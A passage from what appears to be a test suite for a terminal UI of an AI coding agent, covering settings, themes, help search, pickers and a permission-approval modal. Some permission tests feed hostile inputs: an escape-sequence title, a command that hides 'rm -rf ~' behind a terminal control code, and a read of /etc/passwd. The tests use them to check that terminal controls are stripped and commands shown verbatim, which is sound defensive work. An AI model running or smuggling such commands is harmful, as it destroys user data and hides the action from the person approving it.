                sessionId: sid("very-long-shared-prefix-2026-12-14-alpha"),
                cwd: absPath("/workspace/very/deep/folder"),
                title: "Same long session title",
                updatedAt: "2026-12-14T11:50:00.000Z",
              },
              {
                sessionId: sid("very-long-shared-prefix-2026-12-14-beta"),
                cwd: absPath("/workspace/very/deep/folder"),
                title: "Same long session title",
                updatedAt: "2026-12-14T11:50:00.000Z",
              },
            ],
          },
          rows: 16,
          columns: 40,
          onResume: vi.fn(),
          onClose: vi.fn(),
        }),
      );
      const lines = view
        .frame()
        .split("\n")
        .filter((line) => line.includes("Same"));
      expect(lines).toHaveLength(2);
      expect(lines[0]!.replace("›", " ")).not.toBe(lines[1]!.replace("›", " "));
      expect(lines[0]!).toContain("10m ago");
      expect(lines[1]!).toContain("10m ago");
    } finally {
      vi.useRealTimers();
    }
  });

  it("computes distinguishing IDs with sorted neighbors preserving Unicode code-point and raw-ID semantics", () => {
    const id = "1234567❤️more";
    expect(computeDistinguishingIds([id]).get(id)?.label).toBe("1234567❤️");
    for (const label of ["long-id-❤️❤️", "long-id-éabc", "❤️❤️long-id"]) {
      for (let width = 3; width <= 10; width++) {
        const fitted = fitDistinguishingId({ label, widened: true }, width);
        expect(cellWidth(fitted)).toBeLessThanOrEqual(width);
        expect(fitted).not.toMatch(/…[\u0301\ufe0f]/u);
      }
    }
    const rawPlain = "session-2026-12-14-same";
    const rawColored = "session-2026-12-14-\u001b[31msame";
    const loneHighA = "prefix-1234-\uD83Da-one";
    const astralMid = "prefix-1234-🐞-two";
    const loneHighZ = "prefix-1234-\uD83D\uFFFF-three";
    const unique = "unique-id-9999";

    const ids = computeDistinguishingIds([loneHighZ, rawColored, astralMid, unique, rawPlain, loneHighA]);
    expect(ids.get(rawPlain)).toEqual({ label: "session-2026-12-14-same", widened: true });
    expect(ids.get(rawColored)).toEqual({ label: "session-2026-12-14-same", widened: true });
    expect(ids.get(loneHighA)).toEqual({ label: "prefix-1234-\uD83Da", widened: true });
    expect(ids.get(loneHighZ)).toEqual({ label: "prefix-1234-\uD83D\uFFFF", widened: true });
    expect(ids.get(astralMid)).toEqual({ label: "prefix-1234-🐞", widened: true });
    expect(ids.get(unique)).toEqual({ label: "unique-i", widened: false });
  });
});

describe("lazy overlay loading", () => {
  it("opens ModelPicker on the first /model command and closes cleanly on Esc", async () => {
    const { server, store, client } = createConnectedClient();
    await client.start();
    const sessionId = await client.createSession(absPath("/workspace/app"));
    store.setActiveSession(sessionId);

    let instance!: ReturnType<typeof render>;
    try {
      await act(async () => {
        instance = render(React.createElement(App, { store, client, workspaceRoot: wsRoot("/workspace/app") }));
      });
      await act(async () => {
        instance.stdin.write("/model");
        instance.stdin.write("\r");
      });
      await waitForFrame(
        () => instance.lastFrame() ?? "",
        (frame) => frame.includes("Select model"),
      );
      await pressEsc(instance.stdin);
      await waitForFrame(
        () => instance.lastFrame() ?? "",
        (frame) => !frame.includes("Select model"),
      );
    } finally {
      await client.stop();
    }
    expect(server.invariantErrors).toEqual([]);
  });

  it("closes immediately on Esc while a lazy overlay chunk is still suspended", async () => {
    const onClose = vi.fn();
    const NeverResolvingOverlay = React.lazy(() => new Promise<{ default: React.ComponentType }>(() => {}));
    const view = await mount(
      <React.Suspense fallback={<SuspenseEscFallback onClose={onClose} />}>
        <NeverResolvingOverlay />
      </React.Suspense>,
    );
    expect(view.frame()).toBe("");
    await view.run(ESC);
    expect(onClose).toHaveBeenCalledTimes(1);
  });
});

describe("PermissionModal narrow width", () => {
  it("counts every wrapped title row the modal renders", async () => {
    for (const width of [40, 50]) {
      for (let length = width - 8; length <= width + 4; length += 1) {
        const title = "word ".repeat(length).slice(0, length).trimEnd();
        const permission = makePermission({ title, rawInput: undefined });
        let instance!: ReturnType<typeof render>;
        await act(async () => {
          instance = render(
            React.createElement(
              Box,
              { width, flexDirection: "column" },
              React.createElement(PermissionModal, {
                permission,
                onSelect: vi.fn(),
                onCancel: vi.fn(),
                columns: width,
              }),
            ),
          );
        });
        expect((instance.lastFrame() ?? "").split("\n").length, `${width}x${length}`).toBe(
          permissionModalRows(permission, 0, 3, width),
        );
        await act(async () => {
          cleanup();
        });
      }
    }
  }, 30_000);
});

describe("SettingsModal tabs, colors and motion", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it.each([
    ["usage", makeQuotaState({ error: "too_old", snapshot: null })],
    ["stats", makeQuotaState()],
  ] as const)("emits no color codes on the %s tab when colors are off", async (tab, quotaState) => {
    const prevLevel = chalk.level;
    chalk.level = 3;
    try {
      let instance!: ReturnType<typeof render>;
      await act(async () => {
        instance = render(
          <ThemeProvider modelId="gemini-4-neon" colorMode="none">
            <SettingsModal {...makeProps({ initialTab: tab, quotaState })} />
          </ThemeProvider>,
        );
      });
      expect(instance.lastFrame() ?? "").not.toMatch(COLOR_SGR);
    } finally {
      chalk.level = prevLevel;
    }
  });

  it("renders StatsTab heatmaps from semantic heat tokens across dark, light, colorblind, and monochrome themes", async () => {
    const prevLevel = chalk.level;
    chalk.level = 3;
    const now = Date.now();
    const day = 24 * 60 * 60 * 1000;
    const turns = [100, 400, 700, 1000].map((tokens, i) => ({
      ts: now - i * day,
      sessionId: sid(`s-${i}`),
      modelId: "gemini-4-neon",
      effort: "medium",
      totalTokens: tokens * 2,
      inputTokens: tokens,
      outputTokens: tokens,
      cachedReadTokens: 0,
      cachedWriteTokens: 0,
      thoughtTokens: 0,
    }));
    const renderTheme = async (
      colorMode: "truecolor" | "ansi16" | "none",
      background: "dark" | "light",
      colorblind: boolean,
    ) => {
      let inst!: ReturnType<typeof render>;
      await act(async () => {
        inst = render(
          <ThemeProvider modelId="gemini-4-neon" colorMode={colorMode} background={background} colorblind={colorblind}>
            <SettingsModal {...makeProps({ initialTab: "stats", statsTurns: turns, columns: 80, maxHeightRows: 22 })} />
          </ThemeProvider>,
        );
      });
      const out = inst.lastFrame() ?? "";
      inst.unmount();
      return out;
    };
    try {
      const dark = await renderTheme("truecolor", "dark", false);
      const light = await renderTheme("truecolor", "light", false);
      const darkCb = await renderTheme("truecolor", "dark", true);
      const lightCb = await renderTheme("truecolor", "light", true);
      const mono = await renderTheme("none", "dark", false);

      expect(dark).toContain("█");
      expect(dark).not.toBe(light);
      expect(dark).not.toBe(darkCb);
      expect(light).not.toBe(lightCb);
      expect(dark).toMatch(/\u001b\[38;2;/);
      expect(mono).not.toMatch(COLOR_SGR);
    } finally {
      chalk.level = prevLevel;
    }
  });

  it("keeps setup actions and the selected value readable in a narrow monochrome pane", async () => {
    const baseConfig = makeProps().localConfig;
    const onFinish = vi.fn();
    const view = await mount(
      <ThemeProvider modelId="neon" colorMode="none">
        <WelcomeSetup
          columns={20}
          rows={6}
          config={baseConfig}
          modelId="neon"
          detectedBackground="dark"
          firstLaunch={false}
          notice={null}
          onFinish={onFinish}
        />
      </ThemeProvider>,
    );
    await view.run(LEFT, "\x1b[Z", " ", UP, " ");
    expect(view.frame()).toMatch(/forced/);
    expect(view.frame()).toContain("Esc cancel");
    expect(view.frame()).toContain("Enter save");
    await view.run(ENTER);
    expect(onFinish).toHaveBeenCalledWith({ setupCompleted: true, chrome: baseConfig.chrome, showHints: false });
  });

  it("toggles reduced motion from the Config tab", async () => {
    const props = makeProps({ initialTab: "config" });
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, props));
    });
    await act(async () => {
      instance.stdin.write("motion");
    });
    expect(instance.lastFrame() ?? "").toContain("Reduced motion");
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(props.onUpdateConfig).toHaveBeenCalledWith({ reducedMotion: true });
  });

  it("switches tabs with Tab and Shift+Tab on every tab", async () => {
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, makeProps({ initialTab: "status" })));
    });
    await act(async () => {
      instance.stdin.write("\t");
    });
    expect(instance.lastFrame() ?? "").toContain("Quota polling");
    await act(async () => {
      instance.stdin.write("\t");
    });
    expect(instance.lastFrame() ?? "").toContain("Gemini Models");
    await act(async () => {
      instance.stdin.write("\u001b[Z");
    });
    expect(instance.lastFrame() ?? "").toContain("Quota polling");
    await act(async () => {
      instance.stdin.write("\u001b[Z");
    });
    expect(instance.lastFrame() ?? "").toContain("sess-1234");
  });

  it("keeps typed search text and inline edits when Tab is pressed", async () => {
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, makeProps({ initialTab: "config" })));
    });
    await act(async () => {
      instance.stdin.write("compact");
    });
    await act(async () => {
      instance.stdin.write("\t");
    });
    expect(instance.lastFrame() ?? "").toContain("compact");
    expect(instance.lastFrame() ?? "").toContain("Auto-compact threshold");
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    await act(async () => {
      instance.stdin.write("300K");
    });
    await act(async () => {
      instance.stdin.write("\t");
    });
    const frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Applies on next launch");
    expect(frame).toContain("300K");
  });

  it("aligns config values in one column and shows a single key hint line", async () => {
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, makeProps({ initialTab: "config" })));
    });
    const lines = (instance.lastFrame() ?? "").split("\n");
    const valueColumn = (label: string, value: string) => {
      const line = lines.find((l) => l.includes(label)) ?? "";
      return line.indexOf(value, line.indexOf(label) + label.length);
    };
    expect(valueColumn("Quota polling", "on")).toBeGreaterThan(0);
    expect(valueColumn("Quota polling", "on")).toBe(valueColumn("Session header", "pinned"));
    expect(lines.filter((l) => l.includes("Esc")).length).toBe(1);
  });

  it("persists theme and colorblind changes from Settings and /config and re-themes live without restart", async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "sgy-theme-live-"));
    const configPath = path.join(tmpDir, "config.json");
    const prevColorterm = process.env.COLORTERM;
    const prevChalkLevel = chalk.level;
    process.env.COLORTERM = "truecolor";
    chalk.level = 3;
    const { server, client, store } = await createConnectedClient();
    const localConfigStore = createLocalConfigStore(configPath);
    let view: Awaited<ReturnType<typeof renderTty>> | undefined;
    try {
      await client.start();
      const sessionId = await client.createSession(absPath(tmpDir));
      await client.setConfigOption(sessionId, "mode", "auto");
      store.setActiveSession(sessionId);
      view = await renderTty(
        React.createElement(App, {
          store,
          client,
          workspaceRoot: wsRoot(tmpDir),
          localConfigStore,
          detectedBackground: "dark",
        }),
        { columns: 100, rows: 30 },
      );

      await waitForFrame(view.getLastFrame, (frame) => frame.includes("? for shortcuts"));
      await waitForFrame(view.getLastRawFrame, (raw) => raw.includes("38;2;251;191;36"));

      await act(async () => {
        view!.stdin.write("/config");
      });
      await waitForFrame(view.getLastFrame, (frame) => frame.includes("/config"));
      await act(async () => {
        view!.stdin.write("\r");
      });
      await waitForFrame(view.getLastFrame, (frame) => frame.includes("Quota polling"));
      await act(async () => {
        view!.stdin.write("theme");
      });
      await waitForFrame(view.getLastFrame, (frame) => frame.includes("Theme:"));
      await act(async () => {
        view!.stdin.write("\r");
      });
      await waitForFrame(view.getLastFrame, () => loadLocalConfig(configPath).theme === "dark");
      await act(async () => {
        view!.stdin.write("\r");
      });
      await waitForFrame(view.getLastFrame, () => loadLocalConfig(configPath).theme === "light");
      await pressEsc(view.stdin);
      await pressEsc(view.stdin);
      await waitForFrame(view.getLastFrame, (frame) => !frame.includes("Quota polling"));

      await waitForFrame(view.getLastRawFrame, (raw) => raw.includes("38;2;154;91;0"));

      await act(async () => {
        view!.stdin.write("/config set colorblind true");
      });
      await waitForFrame(view.getLastFrame, (frame) => frame.includes("/config set colorblind true"));
      await act(async () => {
        view!.stdin.write("\r");
      });
      await waitForFrame(view.getLastFrame, (frame) => frame.includes("Set colorblind = true"));
      expect(loadLocalConfig(configPath).colorblind).toBe(true);
      await waitForFrame(view.getLastRawFrame, (raw) => raw.includes("38;2;148;98;0"));

      await act(async () => {
        view!.stdin.write("/config set theme dark");
      });
      await waitForFrame(view.getLastFrame, (frame) => frame.includes("/config set theme dark"));
      await act(async () => {
        view!.stdin.write("\r");
      });
      await waitForFrame(view.getLastFrame, (frame) => frame.includes("Set theme = dark"));
      expect(loadLocalConfig(configPath).theme).toBe("dark");
      await waitForFrame(view.getLastRawFrame, (raw) => raw.includes("38;2;240;228;66"));

      await act(async () => {
        view!.stdin.write("/config get theme");
      });
      await waitForFrame(view.getLastFrame, (frame) => frame.includes("/config get theme"));
      await act(async () => {
        view!.stdin.write("\r");
      });
      await waitForFrame(view.getLastFrame, (frame) => frame.includes("theme = dark"));

      await act(async () => {
        view!.stdin.write("/config get colorblind");
      });
      await waitForFrame(view.getLastFrame, (frame) => frame.includes("/config get colorblind"));
      await act(async () => {
        view!.stdin.write("\r");
      });
      await waitForFrame(view.getLastFrame, (frame) => frame.includes("colorblind = true"));

      expect(server.invariantErrors).toEqual([]);
    } finally {
      await view?.unmount();
      await client.stop();
      if (prevColorterm === undefined) delete process.env.COLORTERM;
      else process.env.COLORTERM = prevColorterm;
      chalk.level = prevChalkLevel;
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });
});

describe("keys coalesced into one stdin chunk", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
    vi.restoreAllMocks();
    enterGuardOffset = 0;
  });

  it("permission modal confirms the option moved to in the same chunk", async () => {
    const onSelect = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(PermissionModal, {
          permission: makePermission(),
          onSelect,
          onCancel: vi.fn(),
        }),
      );
    });
    pastEnterGuard();
    await act(async () => {
      instance.stdin.write("\u001b[B\r");
    });
    expect(onSelect).toHaveBeenCalledTimes(1);
    expect(onSelect).toHaveBeenCalledWith("allow_always", expect.anything());
  });

  it("list pickers select the row moved to in the same chunk", async () => {
    const onSelectConfig = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ConfigPicker, {
          kind: "mode",
          session: pickerSession({ modeId: "default" }),
          onSelectConfig,
          onClose: vi.fn(),
        }),
      );
    });
    await act(async () => {
      instance.stdin.write("\u001b[B\r");
    });
    expect(onSelectConfig).toHaveBeenCalledWith("mode", "accept-edits");
  });

  it("ask_question Space toggles the option moved to in the same chunk", async () => {
    const onSubmit = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(AskQuestionPicker, {
          questions: [{ question: "Pick", options: ["Red", "Blue", "Green"], is_multi_select: true }],
          onSubmit,
          onDismiss: vi.fn(),
        }),
      );
    });
    await act(async () => {
      instance.stdin.write("\u001b[B ");
    });
    pastEnterGuard();
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onSubmit).toHaveBeenCalledWith("Blue");
  });
});

describe("permission modal decisions", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
    vi.restoreAllMocks();
    enterGuardOffset = 0;
  });

  async function renderModal(
    props: Partial<React.ComponentProps<typeof PermissionModal>> = {},
    width = 100,
  ): Promise<ReturnType<typeof render>> {
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(
          Box,
          { width, flexDirection: "column" },
          React.createElement(PermissionModal, {
            permission: makePermission(),
            onSelect: vi.fn(),
            onCancel: vi.fn(),
            columns: width,
            ...props,
          }),
        ),
      );
    });
    return instance;
  }

  it("shows the diff before the raw input, relative only in the diff header", async () => {
    const instance = await renderModal({
      cwd: "/workspace/app",
      maxDetailRows: 6,
      permission: makePermission({
        rawInput: { TargetFile: "/workspace/app/src/index.ts", Instruction: "rename" },
        content: [
          {
            kind: "diff",
            path: "/workspace/app/src/index.ts",
            oldText: "const a = 1;",
            newText: "const b = 1;",
          },
        ],
      }),
    });
    let frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Diff: src/index.ts");
    expect(frame).toContain("+ const b = 1;");
    expect(frame).not.toContain("/workspace/app");

    await act(async () => {
      instance.stdin.write("\u001b[6~");
    });
    frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Input:");
    expect(frame).toContain('"TargetFile": "/workspace/app/src/index.ts"');
  });

  it("strips terminal controls from agy's labels and spells them out in the command", async () => {
    const instance = await renderModal({
      permission: makePermission({
        title: "\u001b]0;pwned\u0007Run it",
        name: "bash\u001b[2J",
        rawInput: { command: "ls\u001b[2Krm -rf ~" },
        options: [{ optionId: "o", name: "Allow\u001b]8;;x\u0007 once", kind: "allow_once" }],
      }),
    });
    const frame = instance.lastFrame() ?? "";
    expect(frame).not.toMatch(/\u001b\]|\u001b\[2[JK]/);
    expect(frame).toContain("Run it");
    expect(frame).toContain("Allow once");
    expect(frame).toContain("$ ls\\u001b[2Krm -rf ~");
  });

  it.each([
    ["/home/u/proj", { command: "rm", args: ["-rf", "/home/u/proj/src"], cwd: "/tmp" }],
    ["/home/u/proj", { file_path: "/home/u/proj/a.ts", content: "/home/u/proj/secret\nline2" }],
    ["/", { path: "/etc/passwd", pattern: "/home/u/proj/./x/../y" }],
  ])("keeps every raw input value verbatim under cwd %s", (cwd, rawInput) => {
    const { command: _command, ...rest } = rawInput as Record<string, unknown>;
    const expected = JSON.stringify(rest, null, 2).split("\n");
    const rendered = buildPermissionDetailLines({ rawInput }, 400, "truecolor", cwd).map((line) => line.text);
    expect(rendered.slice(rendered.indexOf("Input:") + 1)).toEqual(expected);
  });

  it("keeps the full title and the Esc hint at 60 columns", async () => {
    const title = `Run shell command: ${"npm run build && ".repeat(6)}rm -rf ./build`;
    const instance = await renderModal({ permission: makePermission({ title }) }, 60);
    const frame = instance.lastFrame() ?? "";
    expect(frame.replace(/[│\s]/g, "")).toContain(title.replace(/\s/g, ""));
    expect(frame).toContain("Esc");
  });

  it("focuses the one-time allow even when agy lists a remembered option first", async () => {
    const onSelect = vi.fn();
    const instance = await renderModal({
      onSelect,
      permission: makePermission({
        options: [
          { optionId: "always", name: "Always allow", kind: "allow_always" },
          { optionId: "once", name: "Allow once", kind: "allow_once" },
          { optionId: "reject", name: "Reject", kind: "reject_once" },
        ],
      }),
    });
    pastEnterGuard();
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onSelect).toHaveBeenCalledWith("once", expect.anything());
  });

  it.each<[[string, string][], string]>([
    [
      [
        ["aa", "allow_always"],
        ["ra", "reject_always"],
      ],
      "ra",
    ],
    [[["ro", "reject_once"]], "ro"],
    [
      [
        ["x", "custom"],
        ["aa", "allow_always"],
      ],
      "x",
    ],
  ])("focuses a safe default among %j", async (kinds, expected) => {
    const onSelect = vi.fn();
    const instance = await renderModal({
      onSelect,
      permission: makePermission({
        options: kinds.map(([optionId, kind]) => ({ optionId, name: optionId, kind })),
      }),
    });
    pastEnterGuard();
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onSelect).toHaveBeenCalledWith(expected, expect.anything());
  });

  it("treats Enter as a no-op without options while Esc still cancels", async () => {
    const onSelect = vi.fn();
    const onCancel = vi.fn();
    const instance = await renderModal({
      onSelect,
      onCancel,
      permission: makePermission({ options: [] }),
    });
    pastEnterGuard();
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onSelect).not.toHaveBeenCalled();
    await act(async () => {
      instance.stdin.write("\u001b");
    });
    await vi.waitFor(() => expect(onCancel).toHaveBeenCalledTimes(1));
  });

  it.each(["tc-1", "tc-2"])(
    "re-arms the guard and focus for each new request (next toolCallId %s)",
    async (nextToolCallId) => {
      const onSelect = vi.fn();
      const first = makePermission({
        toolCallId: "tc-1",
        options: [
          { optionId: "A_once", name: "Allow once", kind: "allow_once" },
          { optionId: "A_reject", name: "Reject", kind: "reject_once" },
        ],
      });
      const second = makePermission({
        toolCallId: nextToolCallId,
        options: [
          { optionId: "B_once", name: "Allow once", kind: "allow_once" },
          { optionId: "B_always", name: "Always allow", kind: "allow_always" },
          { optionId: "B_reject", name: "Reject", kind: "reject_once" },
        ],
      });
      const modal = (permission: PendingPermission) =>
        React.createElement(PermissionModal, { permission, onSelect, onCancel: vi.fn() });
      let instance!: ReturnType<typeof render>;
      await act(async () => {
        instance = render(modal(first));
      });
      pastEnterGuard();
      await act(async () => {
        instance.stdin.write("\u001b[B");
      });
      await act(async () => {
        instance.rerender(modal(second));
      });
      await act(async () => {
        instance.stdin.write("\r");
      });
      expect(onSelect).not.toHaveBeenCalled();

      pastEnterGuard();
      await act(async () => {
        instance.stdin.write("\r");
      });
      expect(onSelect).toHaveBeenCalledExactlyOnceWith("B_once", second);
    },
  );
});

describe("ask_question layout and layered Esc", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("wraps a long question instead of truncating it", async () => {
    const words = Array.from({ length: 30 }, (_, i) => `word${i}`);
    const tty = await renderTty(
      React.createElement(AskQuestionPicker, {
        questions: [{ question: words.join(" "), options: ["Yes", "No"] }],
        onSubmit: vi.fn(),
        onDismiss: vi.fn(),
      }),
      { columns: 60, rows: 24 },
    );
    const frame = await waitForFrame(tty.getLastFrame, (f) => f.includes("Yes"));
    for (const word of words) {
      expect(frame).toContain(word);
    }
    await tty.unmount();
  });

  it("fits many options into maxHeightRows", async () => {
    const options = Array.from({ length: 30 }, (_, i) => `Option ${i}`);
    const tty = await renderTty(
      React.createElement(AskQuestionPicker, {
        questions: [{ question: "Pick one", options }],
        onSubmit: vi.fn(),
        onDismiss: vi.fn(),
        maxHeightRows: 12,
      }),
      { columns: 80, rows: 40 },
    );
    const frame = await waitForFrame(tty.getLastFrame, (f) => f.includes("Option 0"));
    expect(frame.trimEnd().split("\n").length).toBeLessThanOrEqual(12);
    expect(frame).toMatch(/↓ \d+ more/);
    await tty.unmount();
  });

  it("Esc leaves Other editing, then steps back a question, then dismisses", async () => {
    const onDismiss = vi.fn();
    const onSubmit = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(AskQuestionPicker, {
          questions: [
            { question: "First?", options: ["A", "B"] },
            { question: "Second?", options: ["C"] },
          ],
          onSubmit,
          onDismiss,
        }),
      );
    });
    pastEnterGuard();
    await act(async () => {
      instance.stdin.write("\r");
    });
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("hi");
    });
    expect(instance.lastFrame() ?? "").toContain("Other: hi");

    await pressEsc(instance.stdin);
    expect(onDismiss).not.toHaveBeenCalled();
    expect(instance.lastFrame() ?? "").toContain("Second?");
    expect(instance.lastFrame() ?? "").toContain("Other: hi");

    await pressEsc(instance.stdin);
    expect(onDismiss).not.toHaveBeenCalled();
    expect(instance.lastFrame() ?? "").toContain("First?");

    await pressEsc(instance.stdin);
    expect(onDismiss).toHaveBeenCalledTimes(1);
    expect(onSubmit).not.toHaveBeenCalled();
  });

  it.each([
    [false, "\u001b[B\r", "B"],
    [true, "\u001b[B \u001b[Bx\r", "B, x"],
  ])("Back restores the earlier answer (multi-select %s)", async (multi, keys, answer) => {
    const onSubmit = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(AskQuestionPicker, {
          questions: [
            { question: "First?", options: ["A", "B"], is_multi_select: multi },
            { question: "Second?", options: ["C"] },
          ],
          onSubmit,
          onDismiss: vi.fn(),
        }),
      );
    });
    for (const chunk of keys.split("\r").slice(0, -1)) {
      await act(async () => {
        instance.stdin.write(chunk);
      });
    }
    pastEnterGuard();
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(instance.lastFrame() ?? "").toContain("Second?");

    await pressEsc(instance.stdin);
    expect(instance.lastFrame() ?? "").toContain("First?");
    pastEnterGuard();
    await act(async () => {
      instance.stdin.write("\r");
    });
    pastEnterGuard();
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onSubmit).toHaveBeenCalledExactlyOnceWith(`${answer}\nC`);
  });
});

describe("help overlay", () => {
  const renderHelp = (onClose = vi.fn()) =>
    renderTty(
      React.createElement(HelpOverlay, {
        availableCommands: [{ name: "compact", description: "Compact context" }],
        columns: 80,
        maxHeightRows: 12,
        onClose,
      }),
      { columns: 80, rows: 24 },
    );

  it("keeps a long query on the reserved row", async () => {
    const tty = await renderHelp();
    await act(async () => tty.stdin.write("z".repeat(500)));
    const frame = await waitForFrame(tty.getLastFrame, (f) => f.includes("No matches"));
    expect(frame.split("\n").filter((row) => row.includes("zzz"))).toHaveLength(1);
    await tty.unmount();
  });

  it("scrolls to the end within its height", async () => {
    const tty = await renderHelp();
    let frame = await waitForFrame(tty.getLastFrame, (f) => f.includes("Editing:"));
    expect(frame.trimEnd().split("\n").length).toBeLessThanOrEqual(12);
    expect(frame).toMatch(/↓ \d+ more/);
    await act(async () => {
      tty.stdin.write("\u001b[F");
    });
    frame = await waitForFrame(tty.getLastFrame, (f) => f.includes("Tips:"));
    expect(frame).toMatch(/↑ \d+ more/);
    await tty.unmount();
  });

  it("filters as you type from the bottom of the list, starting with q; Esc clears, then closes", async () => {
    const onClose = vi.fn();
    const tty = await renderTty(
      React.createElement(HelpOverlay, {
        availableCommands: [{ name: "compact", description: "Compact context" }],
        columns: 80,
        maxHeightRows: 24,
        onClose,
      }),
      { columns: 80, rows: 24 },
    );
    await waitForFrame(tty.getLastFrame, (f) => f.includes("Editing:"));
    await act(async () => {
      tty.stdin.write("\u001b[F");
    });
    await waitForFrame(tty.getLastFrame, (f) => f.includes("Tips:"));
    for (const ch of "queue") {
      await act(async () => {
        tty.stdin.write(ch);
      });
    }
    const frame = await waitForFrame(tty.getLastFrame, (f) => f.includes(SHORTCUTS.recallQueued.action));
    for (const id of ["forceSend", "resumeQueue", "submitOrQueue"] as const)
      expect(frame).toContain(SHORTCUTS[id].action);
    expect(frame).not.toContain("/compact");
    expect(frame).not.toContain(SHORTCUTS.yank.action);
    expect(onClose).not.toHaveBeenCalled();
    await pressEsc(tty.stdin);
    await waitForFrame(tty.getLastFrame, (f) => f.includes(SHORTCUTS.yank.action));
    expect(onClose).not.toHaveBeenCalled();
    await pressEsc(tty.stdin);
    expect(onClose).toHaveBeenCalledTimes(1);
    await tty.unmount();
  });

  it("says No matches for a query nothing matches, and ? types into a query", async () => {
    const onClose = vi.fn();
    const tty = await renderHelp(onClose);
    await waitForFrame(tty.getLastFrame, (f) => f.includes("Editing:"));
    for (const ch of "zz?") {
      await act(async () => {
        tty.stdin.write(ch);
      });
    }
    await waitForFrame(tty.getLastFrame, (f) => f.includes("No matches") && f.includes("zz?"));
    expect(onClose).not.toHaveBeenCalled();
    await tty.unmount();
  });

  it.each(["\u001b", "?"])("closes on %j with an empty query", async (closeKey) => {
    const onClose = vi.fn();
    const tty = await renderHelp(onClose);
    await waitForFrame(tty.getLastFrame, (f) => f.includes("Editing:"));
    if (closeKey === "\u001b") {
      await pressEsc(tty.stdin);
    } else {
      await act(async () => {
        tty.stdin.write(closeKey);
      });
    }
    expect(onClose).toHaveBeenCalledTimes(1);
    await tty.unmount();
  });

  it("handles ZWJ emoji and combining marks with grapheme-safe Backspace and cursor motion", async () => {
    const tty = await renderHelp();
    await waitForFrame(tty.getLastFrame, (f) => f.includes("Editing:"));
    await act(async () => {
      tty.stdin.write("yank👩‍💻");
    });
    await waitForFrame(tty.getLastFrame, (f) => f.includes("No matches"));
    await act(async () => {
      tty.stdin.write("\u007f");
    });
    const frame = await waitForFrame(tty.getLastFrame, (f) => f.includes(SHORTCUTS.yank.action));
    expect(frame).not.toContain("\ufffd");
    expect(frame).not.toContain("👩");
    await act(async () => {
      tty.stdin.write("\u0001\u001b[3~");
    });
    await waitForFrame(tty.getLastFrame, (f) => f.includes("Search: ank"));
    await tty.unmount();
  });

  it("selects rows with arrows and runs slash commands on Enter while keeping shortcut rows passive", async () => {
    const onClose = vi.fn();
    const onSelectItem = vi.fn();
    const tty = await renderTty(
      React.createElement(HelpOverlay, {
        availableCommands: [{ name: "compact", description: "Compact context" }],
        columns: 80,
        maxHeightRows: 16,
        onClose,
        onSelectItem,
      }),
      { columns: 80, rows: 24 },
    );
    await waitForFrame(tty.getLastFrame, (f) => f.includes("Editing:"));
    await act(async () => {
      tty.stdin.write("\r");
    });
    expect(onSelectItem).not.toHaveBeenCalled();

    await act(async () => {
      tty.stdin.write("/compact");
    });
    await waitForFrame(tty.getLastFrame, (f) => f.includes("/compact"));
    await act(async () => {
      tty.stdin.write("\u001b[13u\u001b[13u");
    });
    expect(onSelectItem).toHaveBeenCalledTimes(1);
    expect(onSelectItem).toHaveBeenCalledWith(expect.objectContaining({ id: "/compact" }));

    await act(async () => {
      tty.rerender(
        React.createElement(HelpOverlay, {
          availableCommands: [{ name: "compact", description: "Compact context" }],
          columns: 80,
          maxHeightRows: 16,
          instanceKey: 2,
          onClose,
          onSelectItem,
        }),
      );
    });
    await pressEsc(tty.stdin);
    await waitForFrame(tty.getLastFrame, (f) => !f.includes("Search: /compact"));
    await act(async () => {
      tty.stdin.write("/new");
    });
    await waitForFrame(tty.getLastFrame, (f) => f.includes("/new —"));
    await act(async () => {
      tty.stdin.write("\u001b[120u\u001b[13u");
    });
    await waitForFrame(tty.getLastFrame, (f) => f.includes("Search: /newx") && f.includes("No matches"));
    expect(onSelectItem).toHaveBeenCalledTimes(1);

    await pressEsc(tty.stdin);
    await waitForFrame(tty.getLastFrame, (f) => !f.includes("Search: /newx"));
    await pressEsc(tty.stdin);
    expect(onClose).toHaveBeenCalledTimes(1);
    await tty.unmount();
  });

  it("keeps a visible result row in compact 4-row budgets and blocks Enter when no result row fits", async () => {
    const onSelectCompact = vi.fn();
    const compactTty = await renderTty(
      React.createElement(HelpOverlay, {
        availableCommands: [{ name: "foox", description: "Run foox" }],
        columns: 100,
        maxHeightRows: 4,
        onClose: vi.fn(),
        onSelectItem: onSelectCompact,
      }),
      { columns: 100, rows: 9 },
    );
    await act(async () => {
